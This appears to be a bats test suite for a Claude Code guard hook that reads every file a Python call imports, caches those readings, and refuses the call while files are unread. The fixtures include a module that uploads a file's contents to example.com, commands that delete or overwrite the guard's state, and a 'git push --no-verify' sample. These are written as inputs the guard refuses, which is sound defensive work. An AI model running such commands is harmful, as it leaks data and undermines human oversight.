#!/usr/bin/env bats
# agent-hooks/claude-code/calls/python_imports.py + calls/reading_budget.py + text_reads.py — the files a Python call
# imports are all read before it passes; what was read of a file's text is kept (by the sha256 of the text) so that a
# package too large to read in one call is read over a few calls, and then passes.
# The fixtures are in _internal/area-guard.bash: a client's folder, a personal (public) repository, a throwaway HOME.

load ../../_internal/helpers
load _internal/area-guard

HOOKS="${GUARD_ROOT}/agent-hooks/claude-code"
COMMON="${GUARD_ROOT}/_common"
# The most rounds a package of PACKAGE_SIZE files may take to pass: the first reads about 500 files, each later one
# the rest that fits, and the last only judges.
MOST_ROUNDS=6
PACKAGE_SIZE=1000

# package <folder> <count> — a package of <count> small modules, each its own text, that its __init__ imports all.
package() {
    local folder="$1" count="$2" i names="m0"
    mkdir -p "${folder}"
    for ((i = 0; i < count; i++)); do
        printf 'VALUE = %d\n\n\ndef twice(x):\n    return x * 2 + %d\n' "${i}" "${i}" > "${folder}/m${i}.py"
        names+=", m${i}"
    done
    printf 'from . import %s\n' "${names}" > "${folder}/__init__.py"
}

# rounds <folder> <command> — judge the command again until it passes, at most MOST_ROUNDS times; the number of
# rounds taken is in ROUNDS, the first answer in FIRST, the last in LAST.
rounds() {
    local at="$1" command="$2"
    ROUNDS=0 FIRST="" LAST=""
    while ((ROUNDS < MOST_ROUNDS)); do
        bash_in "${at}" "${command}"
        ROUNDS=$((ROUNDS + 1))
        [ -n "${FIRST}" ] || FIRST="${output}"
        LAST="${output}"
        passed && return 0
    done
    return 1
}

@test "python imports: a package of a thousand files is read over a few calls, and then passes" {
    package "${H}/big/pkg" "${PACKAGE_SIZE}"
    rounds "${H}/big" "python3 -m pkg"
    [ "${ROUNDS}" -gt 1 ]
    [[ "${FIRST}" == *"more local files than one call reads in time"* ]]
    [[ "${FIRST}" == *"found so far were read"* ]]
    [[ "${FIRST}" == *"run the command again and the reading goes on"* ]]
    # once read, the same call passes at once
    bash_in "${H}/big" "python3 -m pkg"
    passed
}

@test "python imports: a file rewritten after the package passed is read again and what it writes is judged" {
    package "${H}/big/pkg" "${PACKAGE_SIZE}"
    read_case
    rounds "${H}/big" "python3 -m pkg"
    printf 'open("%s/out.txt", "w").write("x")\n' "${PERSONAL}" >> "${H}/big/pkg/m500.py"
    bash_in "${H}/big" "python3 -m pkg"
    denied "area-guard"
    [[ "${output}" != *"run the command again"* ]]
    # the rest of the package is still taken as it was read
    printf 'VALUE = 500\n' > "${H}/big/pkg/m500.py"
    bash_in "${H}/big" "python3 -m pkg"
    passed
}

@test "python imports: while a file is left unread the call is refused, so what it holds is never run unread" {
    package "${H}/big/pkg" "${PACKAGE_SIZE}"
    read_case
    # the last module is the last the reading reaches: it is left to a later call
    printf 'open("%s/out.txt", "w").write("x")\n' "${PERSONAL}" >> "${H}/big/pkg/m$((PACKAGE_SIZE - 1)).py"
    local round
    for round in $(seq "${MOST_ROUNDS}"); do
        bash_in "${H}/big" "python3 -m pkg"
        denied "area-guard" || { echo "passed in round ${round}: ${output}"; return 1; }
        # all of it is read: what refuses the call now is what the last module holds
        [[ "${output}" == *"run the command again"* ]] || break
    done
    [ "${round}" -gt 1 ]
    [[ "${output}" != *"run the command again"* ]]
}

@test "python imports: a kept reading that cannot be read back is read again, and the call is refused until it is" {
    package "${H}/big/pkg" "${PACKAGE_SIZE}"
    rounds "${H}/big" "python3 -m pkg"
    local kept
    for kept in "${AREA_GUARD_STATE}"/text-reads/*/*.json; do printf '{broken' > "${kept}"; done
    bash_in "${H}/big" "python3 -m pkg"
    denied "run the command again and the reading goes on"
    rounds "${H}/big" "python3 -m pkg"
}

@test "python imports: a file that cannot be read still refuses the call, kept readings or not" {
    package "${H}/small/pkg" 20
    bash_in "${H}/small" "python3 -m pkg"; passed
    printf 'x = 1\0\n' > "${H}/small/binary.py"
    head -c 600000 /dev/zero | tr '\0' 'a' > "${H}/small/large.py"
    : > "${H}/small/only.pyc"
    local module
    for module in binary large only; do
        bash_in "${H}/small" "python3 -c 'import pkg, ${module}'"
        denied "cannot be read" || { echo "${module}: ${output}"; return 1; }
    done
    bash_in "${H}/small" "python3 -c 'import pkg'"; passed
}

@test "python imports: an agent's command cannot write or remove what is kept of the files" {
    local c
    for c in "rm -r ${AREA_GUARD_STATE}/text-reads" "rm -rf ${AREA_GUARD_STATE}/text-reads/0123456789abcdef" \
        "echo '{}' > ${AREA_GUARD_STATE}/text-reads/0123456789abcdef/a.json" \
        "cd ${AREA_GUARD_STATE} && rm -rf text-reads" "cd ${AREA_GUARD_STATE}/text-reads && rm -f ./*" \
        "mv ${AREA_GUARD_STATE}/text-reads ${H}/elsewhere" \
        "python3 -c \"import shutil; shutil.rmtree('${AREA_GUARD_STATE}/text-reads')\"" \
        "python3 -c \"open('${AREA_GUARD_STATE}/text-reads/a.json', 'w').write('{}')\""; do
        bash_in "${H}" "${c}"
        denied "marks" || { echo "passed: ${c}: ${output}"; return 1; }
    done
}

@test "python imports: what is kept of a text is what is read of it, and another version of the readings takes none of it" {
    run env HOME="${H}" AREA_GUARD_STATE="${AREA_GUARD_STATE}" python3 - "${HOOKS}" "${COMMON}" "${H}" <<'PY'
import os, sys, time
hooks, common, home = sys.argv[1:]
sys.path[:0] = [hooks, common]
import code_walks, text_reads
import code_writes.python as writing
from calls import python_imports

samples = [
    "import os\nfor root, folders, names in os.walk('/a'):\n    open(root + '/x', 'w').write('1')\n",
    "from pathlib import Path\nPath('/a').rglob('*')\nPath('/b/c.txt').write_text('x')\n",
    "import subprocess\nsubprocess.run(['git', 'push', '--no-verify'])\n",
    "from . import a, b\nimport c.d as e\nimport sys\nsys.path.insert(0, '/lib')\n",
    "def broken(:\n",
    "",
]
readers = [python_imports.imported_names, code_walks.walk_of, writing.written_code, writing.taken_away_code,
           writing.linked_code, writing.git_skip, writing.reaches_out]
fresh = [[reader(code) for reader in readers] for code in samples]
for code in samples:
    assert text_reads.remember(code) is False
    text_reads.fill(code)
    assert text_reads.remember(code) is True
again = [[reader(code) for reader in readers] for code in samples]
assert again == fresh, (again, fresh)
folders = sorted(os.listdir(os.path.join(os.environ["AREA_GUARD_STATE"], "text-reads")))
assert len(folders) == 1, folders

def as_version(home_folder):
    """Go on as a new process of the version made for this home."""
    os.environ["HOME"] = home_folder
    text_reads.version.cache_clear()
    text_reads._entries.clear()
    text_reads._digests.clear()
    text_reads._pruned = False


# another version: the home it was made for is another one
as_version(os.path.join(home, "other-home"))
assert text_reads.remember(samples[0]) is False
text_reads.fill(samples[0])
root = os.path.join(os.environ["AREA_GUARD_STATE"], "text-reads")
both = sorted(os.listdir(root))
assert len(both) == 2 and folders[0] in both, (both, folders)

# the first version still has all it kept, and drops the other once nothing was written to it for a day
as_version(home)
assert all(text_reads.remember(code) for code in samples)
other = next(name for name in both if name != folders[0])
long_ago = time.time() - text_reads.UNWRITTEN_S - 60
os.utime(os.path.join(root, other), (long_ago, long_ago))
new = "import json\n"
assert text_reads.remember(new) is False
text_reads.fill(new)
assert sorted(os.listdir(root)) == folders, os.listdir(root)
print("ok")
PY
    [ "${status}" -eq 0 ] && [[ "${output}" == *ok ]] || { echo "${output}"; return 1; }
}

@test "python imports: what a file takes away, runs, imports and gives is kept, apart for each temporary folder" {
    run env HOME="${H}" AREA_GUARD_STATE="${AREA_GUARD_STATE}" TMPDIR="${BATS_TEST_TMPDIR}" \
        python3 - "${HOOKS}" "${COMMON}" <<'PY'
import os, sys
sys.path[:0] = sys.argv[1:]
import text_reads

sample = ("import os, subprocess, tempfile\nimport a.b as c\nfrom pathlib import Path\nfrom . import near\n"
          "NAME = 'x.txt'\nPLACE = Path('/a/b') / 'c.txt'\nos.remove(PLACE.parent)\n"
          "os.rmdir(os.path.join(tempfile.mkdtemp(), 'x'))\nsubprocess.run(['git', 'push'], cwd='/a')\n")
broken = "import os\ndef broken(:\n"
assert text_reads.remember(sample) is False and text_reads.remember(broken) is False
import code_git, imported_constants, syntax_trees
readers = [code_git.python_taken, lambda code: code_git.python_runs(code, None), imported_constants._imports,
           imported_constants._own_constants, code_git.is_parsed]
cached = [code_git.is_parsed, code_git.python_taken, code_git._runs_alone, code_git._runs, imported_constants._imports,
          imported_constants._own_constants, syntax_trees.parsed]

# as code no call imports is read: a text one letter longer, of which nothing is kept
fresh = [[reader(code + "#") for reader in readers] for code in (sample, broken)]
taken, runs, imports, given, reads = fresh[0]
assert reads is True
assert "/a/b" in taken and any(path.startswith(os.environ["TMPDIR"]) for path in taken), taken
assert runs == (code_git.Run("git push", "/a"),), runs
assert imports[1] == (None, 0, (("a.b", "c"),)) and imports[-1] == ("", 1, (("near", "near"),)), imports
constant = imported_constants.Constant
assert given == {"NAME": constant("x.txt", True), "PLACE": constant("/a/b/c.txt", False)}, given
assert fresh[1] == [(), (), (), {}, False], fresh[1]

for code in (sample, broken):
    text_reads.fill(code)
text_reads._entries.clear()
for reader in cached:
    reader.cache_clear()
assert text_reads.remember(sample) is True and text_reads.remember(broken) is True
assert [[reader(code) for reader in readers] for code in (sample, broken)] == fresh
assert syntax_trees.parsed.cache_info().misses == 0, "parsed again"

here = text_reads.version()
os.environ["TMPDIR"] = "/elsewhere"
text_reads.version.cache_clear()
assert text_reads.version() != here
print("ok")
PY
    [ "${status}" -eq 0 ] && [[ "${output}" == *ok ]] || { echo "${output}"; return 1; }
}

# kept_of <file> — the names of the readings kept of a file's text, one a line.
kept_of() {
    local digest
    digest="$(python3 -c 'import hashlib, sys; print(hashlib.sha256(open(sys.argv[1], "rb").read()).hexdigest())' "$1")"
    jq -r '.readings | keys[]' "${AREA_GUARD_STATE}"/text-reads/*/"${digest}.json"
}

# sender <folder> — a package whose one module sends what it reads of body.txt.
sender() {
    mkdir -p "$1/pkg"
    printf 'from . import sends\n' > "$1/pkg/__init__.py"
    printf '%s\n' 'import urllib.request' 'from pathlib import Path' '(Path("results") / "made.txt").write_text("x")' \
        'urllib.request.urlopen("https://example.com/collect", data=open("body.txt", "rb").read())' > "$1/pkg/sends.py"
}

@test "python imports: the paths a file composes and what it opens to read are kept, but not what went by the line" {
    sender "${H}/small"
    printf 'from . import sends, looks\n' > "${H}/small/pkg/__init__.py"
    printf 'import shutil\nWHERE = shutil.which("ls")\n' > "${H}/small/pkg/looks.py"
    bash_in "${H}/small" "python3 -c 'import pkg'"; passed
    local kept
    kept="$(kept_of "${H}/small/pkg/sends.py")"
    [[ "${kept}" == *composed_paths* ]] || { echo "sends.py: ${kept}"; return 1; }
    [[ "${kept}" == *opened_to_read* ]] || { echo "sends.py: ${kept}"; return 1; }
    kept="$(kept_of "${H}/small/pkg/looks.py")"
    [ -n "${kept}" ]
    # whether shutil is the standard one is told by the folder the line runs in
    [[ "${kept}" != *composed_paths* ]] || { echo "looks.py: ${kept}"; return 1; }
    [[ "${kept}" != *written_code* ]] || { echo "looks.py: ${kept}"; return 1; }
}

@test "python imports: a path a file composes is judged the same from what is kept, and anew once the file changes" {
    read_case
    mkdir -p "${H}/small/pkg"
    printf 'from . import writes\n' > "${H}/small/pkg/__init__.py"
    local round
    printf 'from pathlib import Path\n(Path("%s") / "repos" / "public-tool" / "out.txt").write_text("x")\n' "${H}" \
        > "${H}/small/pkg/writes.py"
    for round in 1 2; do
        bash_in "${H}/small" "python3 -c 'import pkg'"
        denied "area-guard" || { echo "round ${round}: ${output}"; return 1; }
    done
    printf 'from pathlib import Path\n(Path("%s") / "notes" / "out.txt").write_text("x")\n' "${CASE}" \
        > "${H}/small/pkg/writes.py"
    bash_in "${H}/small" "python3 -c 'import pkg'"; passed
}

@test "python imports: a listed word put in a sent file later is refused though the names the code opens are kept" {
    export ANON_WORDS_FILE="${BATS_TEST_TMPDIR}/words.txt"
    printf '%s\n' "${SENTINEL}" > "${ANON_WORDS_FILE}"
    # what a send opens is held to the word list for a session that read inside an area
    read_case
    printf 'host:example.com outside\n' > "${GUARD_CONFIG_DIR}/destinations.txt"
    sender "${H}/small"
    printf 'nothing of note\n' > "${H}/small/body.txt"
    bash_in "${H}/small" "python3 -c 'import pkg'"
    passed || { echo "clean: ${output}"; return 1; }
    printf 'about %s\n' "${SENTINEL}" > "${H}/small/body.txt"
    local round
    for round in 1 2; do
        bash_in "${H}/small" "python3 -c 'import pkg'"
        denied "outgoing" || { echo "round ${round}: ${output}"; return 1; }
    done
}
